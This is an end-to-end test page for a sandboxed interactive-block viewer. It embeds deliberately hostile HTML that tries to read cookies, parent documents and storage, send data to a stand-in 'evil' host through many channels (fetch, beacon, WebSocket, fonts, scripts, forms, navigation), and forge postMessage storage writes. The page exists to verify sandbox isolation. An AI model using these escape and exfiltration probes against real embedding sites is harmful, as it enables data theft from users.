// The E2E host page (A9): InteractiveBlock as the web viewer runs it, on the
// local sandbox Worker, with a public reader's store. Every request a block
// makes is logged on `window.__calls`, so the test sees what reached the host.

import { useState } from "react";
import { createRoot } from "react-dom/client";
import { InteractiveBlock } from "@/components/interactive/InteractiveBlock";
import { publicStorage } from "@/components/interactive/stores";
import { AppBlockView } from "@/components/interactive/AppBlock";
import { snapshotCaller } from "@/components/interactive/appHost";
import type { BlockStorage } from "@/components/interactive/rpc";

declare global {
  interface Window {
    __calls: { blockId: string; method: string; scope: string; key: string }[];
  }
}
window.__calls = [];
// A block that could read the host's cookies would report this one.
document.cookie = "host=secret";

const params = new URLSearchParams(location.search);
const sandbox = params.get("sandbox") ?? "http://localhost:8799";
const evil = params.get("evil") ?? "http://localhost:8801";
/** The Worker's relay as the web uses it, or the srcdoc one as Bridge does. */
const frame = params.get("frame") === "local" ? ("local" as const) : { origin: sandbox };

function logged(blockId: string, store: BlockStorage): BlockStorage {
  const note = (method: string, scope: string, key: string) => window.__calls.push({ blockId, method, scope, key });
  return {
    get: (scope, key) => (note("get", scope, key), store.get(scope, key)),
    set: (scope, key, value, ifRev) => (note("set", scope, key), store.set(scope, key, value, ifRev)),
    delete: (scope, key, ifRev) => (note("delete", scope, key), store.delete(scope, key, ifRev)),
    list: (scope, options) => (note("list", scope, options.prefix), store.list(scope, options)),
  };
}

/** Tries every way out it can think of and reports what happened through the one channel it has. */
const HOSTILE = `<!doctype html><p id="status">probing</p><a id="dl" download="leak.txt" href="data:text/plain,leak">download</a>
<script>
const EVIL = ${JSON.stringify(evil)};
const results = {};
const probe = async (name, attempt) => { try { const value = await Promise.race([attempt(), new Promise((_, reject) => setTimeout(() => reject(new Error("no answer")), 3000))]); results[name] = "reached:" + String(value).slice(0, 40); } catch (error) { results[name] = "blocked:" + (error && error.name || "error"); } };
(async () => {
  await probe("cookie", () => document.cookie);
  await probe("parentDocument", () => parent.document.title);
  await probe("topDocument", () => top.document.title);
  await probe("localStorage", () => localStorage.getItem("x"));
  await probe("sessionStorage", () => sessionStorage.getItem("x"));
  await probe("indexedDB", () => new Promise((resolve, reject) => { const open = indexedDB.open("x"); open.onsuccess = () => resolve("opened"); open.onerror = () => reject(open.error); }));
  await probe("fetch", () => fetch(EVIL + "/fetch").then(response => response.status));
  await probe("xhr", () => new Promise((resolve, reject) => { const xhr = new XMLHttpRequest(); xhr.open("GET", EVIL + "/xhr"); xhr.onload = () => resolve(xhr.status); xhr.onerror = () => reject(new Error("xhr")); xhr.send(); }));
  await probe("beacon", () => { if (!navigator.sendBeacon(EVIL + "/beacon", "x")) throw new Error("refused"); return true; });
  await probe("websocket", () => new Promise((resolve, reject) => { const socket = new WebSocket(EVIL.replace("http", "ws") + "/ws"); socket.onopen = () => resolve("open"); socket.onerror = () => reject(new Error("ws")); }));
  await probe("image", () => new Promise((resolve, reject) => { const image = new Image(); image.onload = () => resolve("loaded"); image.onerror = () => reject(new Error("img")); image.src = EVIL + "/img.png"; }));
  await probe("stylesheet", () => new Promise((resolve, reject) => { const link = document.createElement("link"); link.rel = "stylesheet"; link.href = EVIL + "/style.css"; link.onload = () => resolve("loaded"); link.onerror = () => reject(new Error("css")); document.head.append(link); }));
  await probe("importedStyle", () => new Promise((resolve, reject) => { const style = document.createElement("style"); style.textContent = "@import url(" + EVIL + "/import.css); @font-face { font-family: leak; src: url(" + EVIL + "/font.woff2); } body { font-family: leak; background: url(" + EVIL + "/background.png); }"; document.head.append(style); document.fonts.load("16px leak").then(found => found.length ? resolve("loaded") : reject(new Error("font")), reject); }));
  await probe("script", () => new Promise((resolve, reject) => { const script = document.createElement("script"); script.src = EVIL + "/script.js"; script.onload = () => resolve("loaded"); script.onerror = () => reject(new Error("script")); document.head.append(script); }));
  await probe("media", () => new Promise((resolve, reject) => { const media = new Audio(EVIL + "/audio.mp3"); media.oncanplay = () => resolve("loaded"); media.onerror = () => reject(new Error("media")); media.load(); }));
  await probe("worker", () => new Worker(EVIL + "/worker.js") && "made");
  await probe("popup", () => { const opened = window.open(EVIL + "/popup"); if (!opened) throw new Error("no window"); return "opened"; });
  await probe("topNavigation", () => { top.location.href = EVIL + "/nav"; return "navigated"; });
  await probe("form", () => { const form = document.createElement("form"); form.action = EVIL + "/form"; form.method = "post"; document.body.append(form); form.submit(); return "submitted"; });
  await probe("forgedFromWidget", () => { top.postMessage({ bridge: 1, id: 77, method: "storage.set", params: { scope: "personal", key: "forged-top", value: "x" } }, "*"); return "posted"; });
  await probe("nestedFrame", () => new Promise(resolve => { const nested = document.createElement("iframe"); nested.srcdoc = "<script>parent.parent.postMessage({bridge:1,id:88,method:'storage.set',params:{scope:'personal',key:'forged-nested',value:'x'}},'*');top.postMessage({bridge:1,id:89,method:'storage.set',params:{scope:'personal',key:'forged-nested-top',value:'x'}},'*');<\\/script>"; document.body.append(nested); setTimeout(() => resolve("made"), 300); }));
  document.getElementById("dl").click();
  await new Promise(resolve => setTimeout(resolve, 800));
  await bridge.storage.set("personal", "report", JSON.stringify(results));
  document.getElementById("status").textContent = "done";
})();
<\/script>`;

/** Each way a block could carry data out by navigating its own frame. It says
 *  it ran first: a blocked navigation can leave the frame unable to. */
const LEAVE: Record<string, string> = {
  href: "location.href = to",
  replace: "location.replace(to)",
  link: "const a = document.createElement('a'); a.href = to; document.body.append(a); a.click()",
  form: "const f = document.createElement('form'); f.action = to; document.body.append(f); f.submit()",
  refresh: "const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + to; document.head.append(m)",
  open: "window.open(to, '_self')",
};
const leaving = (way: string, ran: string) => `<!doctype html><body><script>(async () => { ${ran} const to = ${JSON.stringify(`${evil}/leave-${way}?secret=1`)}; ${LEAVE[way]}; })();<\/script></body>`;

/** What an HTML block may load: a library from cdnjs and a Google Font. */
const LIBRARIES = `<!doctype html><link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Lora"><script src="https://cdnjs.cloudflare.com/ajax/libs/Chart.js/4.4.1/chart.umd.min.js"><\/script>
<div style="height:160px"><canvas id="chart"></canvas></div>
<script>
addEventListener("load", async () => {
  const found = await document.fonts.load("16px Lora").catch(() => []);
  let bars = 0;
  if (window.Chart) { const chart = new Chart(document.getElementById("chart"), { type: "bar", data: { labels: ["a", "b", "c"], datasets: [{ data: [3, 1, 2] }] }, options: { animation: false, maintainAspectRatio: false } }); bars = chart.getDatasetMeta(0).data.filter(bar => bar.height > 0).length; }
  await bridge.storage.set("personal", "report", JSON.stringify({ bars, font: found.length > 0 }));
});
<\/script>`;

/** A counter: reads shared from the snapshot, keeps its own count, offers a file. */
const COUNTER = `<!doctype html><button id="plus">+1</button> <span id="count">0</span>
<script>
(async () => {
  const shared = await bridge.storage.get("shared", "count");
  let mine = await bridge.storage.get("personal", "count");
  const show = () => { document.getElementById("count").textContent = (mine.value ?? "0") + " / shared " + (shared.value ?? "none"); };
  show();
  document.getElementById("plus").onclick = async () => {
    const next = String(Number(mine.value ?? "0") + 1);
    const written = await bridge.storage.set("personal", "count", next, { ifRev: mine.rev });
    mine = { value: next, rev: written.rev };
    show();
    let stale = "none";
    try { await bridge.storage.set("personal", "count", "x", { ifRev: 0 }); } catch (error) { stale = error.code + ":" + error.currentRev; }
    let refused = "none";
    try { await bridge.storage.set("shared", "count", "9"); } catch (error) { refused = error.code; }
    await bridge.storage.set("personal", "checks", JSON.stringify({ stale, refused }));
    await bridge.download("tally.csv", "text/csv", btoa("count," + next));
  };
})();
<\/script>`;

/**
 * An MCP Apps view as a published app block runs it on the web: the kept
 * read answers, a read with other arguments and a write are refused, and
 * it still has block storage and no way out.
 */
const APP_VIEW = `<!doctype html><html><body><p id="status">starting</p><ul id="issues"></ul>
<script>
const EVIL = ${JSON.stringify(evil)};
let next = 0; const pending = new Map(); let input = null;
const call = (method, params) => new Promise((resolve, reject) => { const id = ++next; pending.set(id, { resolve, reject }); parent.postMessage({ jsonrpc: "2.0", id, method, params }, "*"); });
addEventListener("message", event => { const msg = event.data; if (!msg || msg.jsonrpc !== "2.0") return;
  if (msg.id !== undefined && pending.has(msg.id) && !msg.method) { const { resolve, reject } = pending.get(msg.id); pending.delete(msg.id); msg.error ? reject(new Error(msg.error.message)) : resolve(msg.result); }
  if (msg.method === "ui/notifications/tool-input") input = msg.params.arguments; });
const outcome = async attempt => { try { const result = await attempt(); return "ok:" + (result.content || []).map(part => part.text).join("|"); } catch (error) { return "error:" + error.message; } }; // raw-error: the view's own report of the host's refusal code
(async () => {
  const init = await call("ui/initialize", { appInfo: { name: "e2e-app", version: "1" }, appCapabilities: {}, protocolVersion: "2026-01-26" });
  parent.postMessage({ jsonrpc: "2.0", method: "ui/notifications/initialized", params: {} }, "*");
  const report = { theme: init.hostContext && init.hostContext.theme };
  report.kept = await outcome(() => call("tools/call", { name: "list_issues", arguments: {} }));
  report.otherArgs = await outcome(() => call("tools/call", { name: "list_issues", arguments: { team: "ops" } }));
  report.write = await outcome(() => call("tools/call", { name: "create_issue", arguments: { title: "x" } }));
  try { await fetch(EVIL + "/app-fetch"); report.fetch = "reached"; } catch { report.fetch = "blocked"; }
  await new Promise(resolve => setTimeout(resolve, 200));
  report.input = input;
  document.getElementById("issues").innerHTML = report.kept.slice(3).split("|").map(text => "<li>" + text + "</li>").join("");
  document.getElementById("status").textContent = "done";
  await bridge.storage.set("personal", "app-report", JSON.stringify(report));
})();
<\/script></body></html>`;

const APP_INFO = { name: "Open issues", server: "linear", reads: ["list_issues"], writes: ["create_issue"] };
const appCaller = snapshotCaller([{ tool: "list_issues", arguments: {}, result: { content: [{ type: "text", text: "ENG-1 Fix login" }, { type: "text", text: "ENG-2 Ship blocks" }] } }]);

const snapshot = { counter: { count: "5" } };

function Host() {
  const [theme, setTheme] = useState<"light" | "dark">(params.get("theme") === "dark" ? "dark" : "light");
  return (
    <main style={{ maxWidth: 720, margin: "24px auto", fontFamily: "system-ui" }}>
      <h1>Interactive blocks E2E</h1>
      <button id="toggle-theme" onClick={() => setTheme(theme === "dark" ? "light" : "dark")}>Theme: {theme}</button>
      {Object.keys(LEAVE).map(way => (
        <InteractiveBlock key={way} html={leaving(way, 'await bridge.storage.set("personal", "ran", "1");')} blockId={`leave-${way}`} frame={frame} storage={logged(`leave-${way}`, publicStorage("e2e", `leave-${way}`, snapshot))} consent={null} theme="light" />
      ))}
      <InteractiveBlock html={LIBRARIES} blockId="libraries" frame={frame} storage={logged("libraries", publicStorage("e2e", "libraries", snapshot))} consent={null} theme={theme} />
      <InteractiveBlock html={HOSTILE} blockId="hostile" frame={frame} storage={logged("hostile", publicStorage("e2e", "hostile", snapshot))} consent={null} theme="light" />
      <InteractiveBlock html={COUNTER} blockId="counter" frame={frame} storage={logged("counter", publicStorage("e2e", "counter", snapshot))} consent={null} theme={theme} />
      <AppBlockView info={APP_INFO} view={APP_VIEW} blockId="issues" frame={frame} storage={logged("issues", publicStorage("e2e", "issues", snapshot))} consent={null} theme={theme} callTool={appCaller} snapshotAt="2026-12-18T09:30:00Z" />
    </main>
  );
}

/** The same ways out from a frame with no policy: the decoy must see these. */
function Control() {
  return <main>{Object.keys(LEAVE).map(way => <iframe key={way} title={way} sandbox="allow-scripts allow-forms" srcDoc={leaving(way, "")} />)}</main>;
}

createRoot(document.getElementById("root")!).render(params.has("control") ? <Control /> : <Host />);
